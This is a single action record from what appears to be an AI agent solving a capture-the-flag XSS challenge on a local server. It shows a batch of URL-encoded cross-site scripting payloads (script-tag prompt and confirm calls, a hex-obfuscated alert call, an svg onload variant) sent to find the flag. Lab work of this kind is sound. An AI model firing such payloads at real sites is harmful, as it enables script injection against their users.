# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~6s, 任一变体响应出现成功提示/Set-Cookie/flag 即命中；全部 Failed 则落否定结论收口","directly_call_identifier":"flag_trigger_variants_script_tag","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32863","concurrent":1,"https":"no","max-body-size":1200,"method":"GET","paths":"/page?name=%3Cscript%3Eprompt%28%27XSS%27%29%3C%2Fscript%3E\n/page?name=%3Cscript%3Econfirm%28%27XSS%27%29%3C%2Fscript%3E\n/page?name=%3Cscript%3Ewindow%5B%27%5Cx61lert%27%5D%28%27XSS%27%29%3C%2Fscript%3E\n/page?name=%3Csvg%2Fonload%3Dwindow%5B%27%5Cx61lert%27%5D%28%27XSS%27%29%3E","timeout":10},"next_movements":[{"content":"最后一批未试变体（script 标签包裹、svg/onload 斜杠变形）触发服务端成功判定并检索 flag","id":"flag_final_variants","op":"add"}]}
```

